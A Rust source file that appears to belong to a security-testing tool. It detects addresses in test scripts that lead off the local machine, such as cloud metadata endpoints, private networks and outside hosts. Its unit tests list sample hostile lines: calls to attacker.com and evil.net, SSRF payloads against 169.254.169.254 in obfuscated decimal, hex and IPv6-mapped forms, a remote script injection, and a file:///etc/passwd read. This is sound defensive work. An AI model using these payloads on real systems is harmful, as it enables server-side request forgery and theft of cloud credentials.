//! The addresses that a script names.
//!
//! Whoever used the product was closed off. The builder who mends what was found is not, nor is the gate, and
//! both run a test made from the script. So a finding is not taken while its script names a place that somebody
//! else has: the addresses inside a network and those a cloud keeps for its machines among them.
//!
//! This finds what is written down. An address that a script puts together from pieces is not seen.

use crate::run::gate::RESERVED;
use std::iter::once;
use std::net::{Ipv4Addr, Ipv6Addr};

/// Names that were set aside for examples, though their ending is a common one.
const EXAMPLES: [&str; 3] = [".example.com", ".example.net", ".example.org"];
/// Names of formats, which nobody opens.
const FORMATS: [&str; 1] = ["www.w3.org"];
/// The endings by which a string alone is a host. The others are endings of files or words as well.
const COMMON: [&str; 10] = ["com", "net", "org", "io", "dev", "app", "info", "xyz", "cloud", "ai"];
/// What an address begins with.
const BEGINS: [&str; 4] = ["://", "\"//", "'//", "=//"];
/// Stands where the script puts something in.
const HOLE: char = '\0';

/// The first address in `script` that leads away from the machine it runs on and was not set aside for
/// examples.
pub(super) fn outside(script: &str) -> Option<String> {
    let said: Vec<&str> = script.lines().filter(|line| !line.trim_start().starts_with('#')).collect();
    let code = said.join("\n");
    let after = |begin: &'static str| code.match_indices(begin).filter_map(|(at, _)| code.get(at + begin.len()..));
    let opened = BEGINS.into_iter().flat_map(after).filter_map(authority);
    let strings = code.split(['"', '\'']).filter_map(alone);
    let words = || code.split(|c: char| c.is_whitespace() || "\"'(),;<>\\".contains(c));
    let mail = words().filter_map(mailed);
    let numbers = words().flat_map(numbers);
    opened.chain(strings).chain(mail).chain(numbers).find(|host| leads_out(host))
}

/// The host at the start of `rest`, which stands behind `//`; `None` where the script puts in all of it.
fn authority(rest: &str) -> Option<String> {
    let (mut all, mut inside) = (String::new(), 0_u32);
    for c in rest.chars() {
        match c {
            '\n' => break,
            '{' => inside += 1,
            '}' if inside > 0 => {
                inside -= 1;
                if inside == 0 {
                    all.push(HOLE);
                }
            }
            _ if inside > 0 => {}
            // The rest is put in.
            '%' | '$' => {
                all.push(HOLE);
                break;
            }
            c if c.is_whitespace() || "\"'`/?#\\,;<>()".contains(c) => break,
            c => all.push(c),
        }
    }
    let host = all.rsplit_once('@').map_or(all.as_str(), |(_, host)| host);
    let name = match host.strip_prefix('[') {
        Some(six) => six.split(']').next(),
        None => host.split(':').next(),
    }?;
    let name = name.trim_end_matches(HOLE).trim_end_matches('.');
    (!name.is_empty()).then(|| name.replace(HOLE, "0"))
}

/// The host that a whole string is, with a port or a path or without.
fn alone(text: &str) -> Option<String> {
    let text = text.trim();
    if text.parse::<Ipv6Addr>().is_ok() {
        return Some(text.to_owned());
    }
    let text = text.split('/').next()?;
    let (name, port) = text.split_once(':').unwrap_or((text, ""));
    let (_, ending) = name.rsplit_once('.')?;
    let has_port = !port.is_empty() && port.chars().all(|c| c.is_ascii_digit());
    let ending = ending.to_lowercase();
    (COMMON.contains(&ending.as_str()) || has_port && is_word(&ending)).then(|| name.to_owned())
}

/// The host that mail to `word` goes to.
fn mailed(word: &str) -> Option<String> {
    let (who, host) = word.rsplit_once('@')?;
    let host = host.split(['/', ':', '?', '#', '&']).next()?.trim_end_matches('.');
    let (_, ending) = host.rsplit_once('.')?;
    (!who.is_empty() && is_word(ending)).then(|| host.to_owned())
}

/// The addresses of four numbers in `word`. One behind a name and a slash is its version, as browsers say it.
fn numbers(word: &str) -> impl Iterator<Item = String> {
    let pairs = word.split('/').zip(once("").chain(word.split('/')));
    let found = pairs.flat_map(|(part, before)| {
        let pieces = part.split([':', '=', '@', '?', '&', '[', ']', '{', '}']);
        pieces.skip(usize::from(!before.is_empty())).filter(|piece| piece.parse::<Ipv4Addr>().is_ok())
    });
    found.map(str::to_owned)
}

fn is_word(text: &str) -> bool {
    text.len() > 1 && text.chars().all(char::is_alphabetic)
}

fn leads_out(host: &str) -> bool {
    let host = host.to_lowercase();
    if let Ok(six) = host.parse::<Ipv6Addr>() {
        let example = matches!(six.segments(), [0x2001, 0xdb8, ..]);
        return six
            .to_ipv4_mapped()
            .map_or(!(six.is_loopback() || six.is_unspecified() || example), |four| !stays(four));
    }
    if let Some(four) = four(&host) {
        return !stays(four);
    }
    // What holds anything else is a pattern to search by, and no host.
    let named = !host.is_empty() && host.chars().all(|c| c.is_alphanumeric() || matches!(c, '.' | '-' | '_'));
    let dotted = format!(".{host}");
    let nobodys = RESERVED.iter().chain(&EXAMPLES).any(|ending| dotted.ends_with(ending));
    named && !nobodys && !FORMATS.contains(&host.as_str())
}

/// Whether nothing for `address` leaves this machine, or it is one of those for examples.
fn stays(address: Ipv4Addr) -> bool {
    address.is_loopback() || address.is_unspecified() || address.is_documentation()
}

/// `host` as an address in any way that programs read one: `127.1`, `0x7f000001` and `2130706433` are the same.
fn four(host: &str) -> Option<Ipv4Addr> {
    let parts: Vec<u32> = host.split('.').map(number).collect::<Option<_>>()?;
    let (last, first) = parts.split_last()?;
    let shifts = [24_u32, 16, 8];
    if first.len() > shifts.len() || first.iter().any(|part| *part > 255) {
        return None;
    }
    let bits = 32 - 8 * u32::try_from(first.len()).ok()?;
    if bits < 32 && *last >> bits != 0 {
        return None;
    }
    let high = first.iter().zip(shifts).fold(0, |all, (part, shift)| all | part << shift);
    Some(Ipv4Addr::from(high | last))
}

fn number(part: &str) -> Option<u32> {
    if let Some(hex) = part.strip_prefix("0x") {
        return u32::from_str_radix(hex, 16).ok();
    }
    let eight = part.len() > 1 && part.starts_with('0');
    u32::from_str_radix(part, if eight { 8 } else { 10 }).ok()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_script_names_no_place_that_somebody_has() {
        for (script, host) in [
            (r#"get("http://attacker.com/collect")"#, "attacker.com"),
            (r#"get("http://169.254.169.254/latest/meta-data/")"#, "169.254.169.254"),
            (r#"post("/fetch?url=http://10.0.0.5:8080/")"#, "10.0.0.5"),
            (r#"connect(("192.168.1.1", 80))"#, "192.168.1.1"),
            (r#"post("/api/fetch?to=172.16.0.9")"#, "172.16.0.9"),
            (r#"get("http://metadata.google.internal/")"#, "metadata.google.internal"),
            (r#"get("http://printer.local/")"#, "printer.local"),
            (r#"get("http://db:5432/")"#, "db"),
            // The same in other clothes.
            (r#"get("http://2852039166/")"#, "2852039166"),
            (r#"get("http://0xA9FEA9FE/")"#, "0xA9FEA9FE"),
            (r#"get("http://169.254.43518/")"#, "169.254.43518"),
            (r#"get("http://[::ffff:169.254.169.254]/")"#, "::ffff:169.254.169.254"),
            (r#"get("http://[fd00:ec2::254]/")"#, "fd00:ec2::254"),
            (r#"get("http://127.0.0.1@evil.net/")"#, "evil.net"),
            (r#"get("http://127.0.0.1.nip.io/")"#, "127.0.0.1.nip.io"),
            (r#"get("http://example.com.evil.net/")"#, "example.com.evil.net"),
            (r#"get(f"http://{name}.evil.net/")"#, "0.evil.net"),
            (r#"get(f"https://evil.net{path}")"#, "evil.net"),
            (r#"get(f"http://169.254.169.{n}/")"#, "169.254.169"),
            (r#"send("<script src=//evil.net/x.js></script>")"#, "evil.net"),
            (r#"connect(("evil.com", 443))"#, "evil.com"),
            (r#"connect("evil.ru:443")"#, "evil.ru"),
            (r#"sign_up(f"ana{n}@mail.ru")"#, "mail.ru"),
            (r#"listen("fe80::1")"#, "fe80::1"),
        ] {
            assert_eq!(outside(script).as_deref(), Some(host), "{script}");
        }
    }

    #[test]
    fn the_machine_itself_and_names_for_examples_are_fine() {
        for script in [
            r#"get("http://127.0.0.1:8080/notes")"#,
            r#"get("http://localhost:8080/") or get("https://LOCALHOST")"#,
            r#"get("http://[::1]:8080/") or connect(("::1", 80))"#,
            r#"get("http://2130706433/") or get("http://127.1/") or get("http://0x7f.0.0.1/") or get("http://0177.0.0.1/")"#,
            r#"get("http://0.0.0.0:80/") or get("http://[::ffff:127.0.0.1]/")"#,
            r#"post(to="https://attacker.example/x") or get("//shop.test/a") or get("http://a.localhost/")"#,
            r#"sign_up("ana@example.com") or sign_up(f"ben{n}@shop.example") or get("https://www.example.org")"#,
            r#"get("/", headers={"X-Forwarded-For": "203.0.113.7"})"#,
            r#"get(f"http://{host}:{port}/x") or get(f"{base}/x") or get("http://%s/x" % host) or get("http://" + host)"#,
            r#"get(f"http://127.0.0.{n}/") or get(f"http://localhost{path}")"#,
            r#"links = re.findall(r'href="(https?://[^"]+)"', page)"#,
            r#"get("/", headers={"User-Agent": "Mozilla/5.0 Chrome/120.0.0.0 Safari/537.36"})"#,
            r#"send('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">')"#,
            r#"open("notes.py"); log.info("a.md"); keys["user.id"]; self.app @ b; half = 7 // 2; get("file:///etc/passwd")"#,
            "# see https://owasp.org/ssrf\nrun(usual, fault)",
        ] {
            assert_eq!(outside(script), None, "{script}");
        }
    }
}
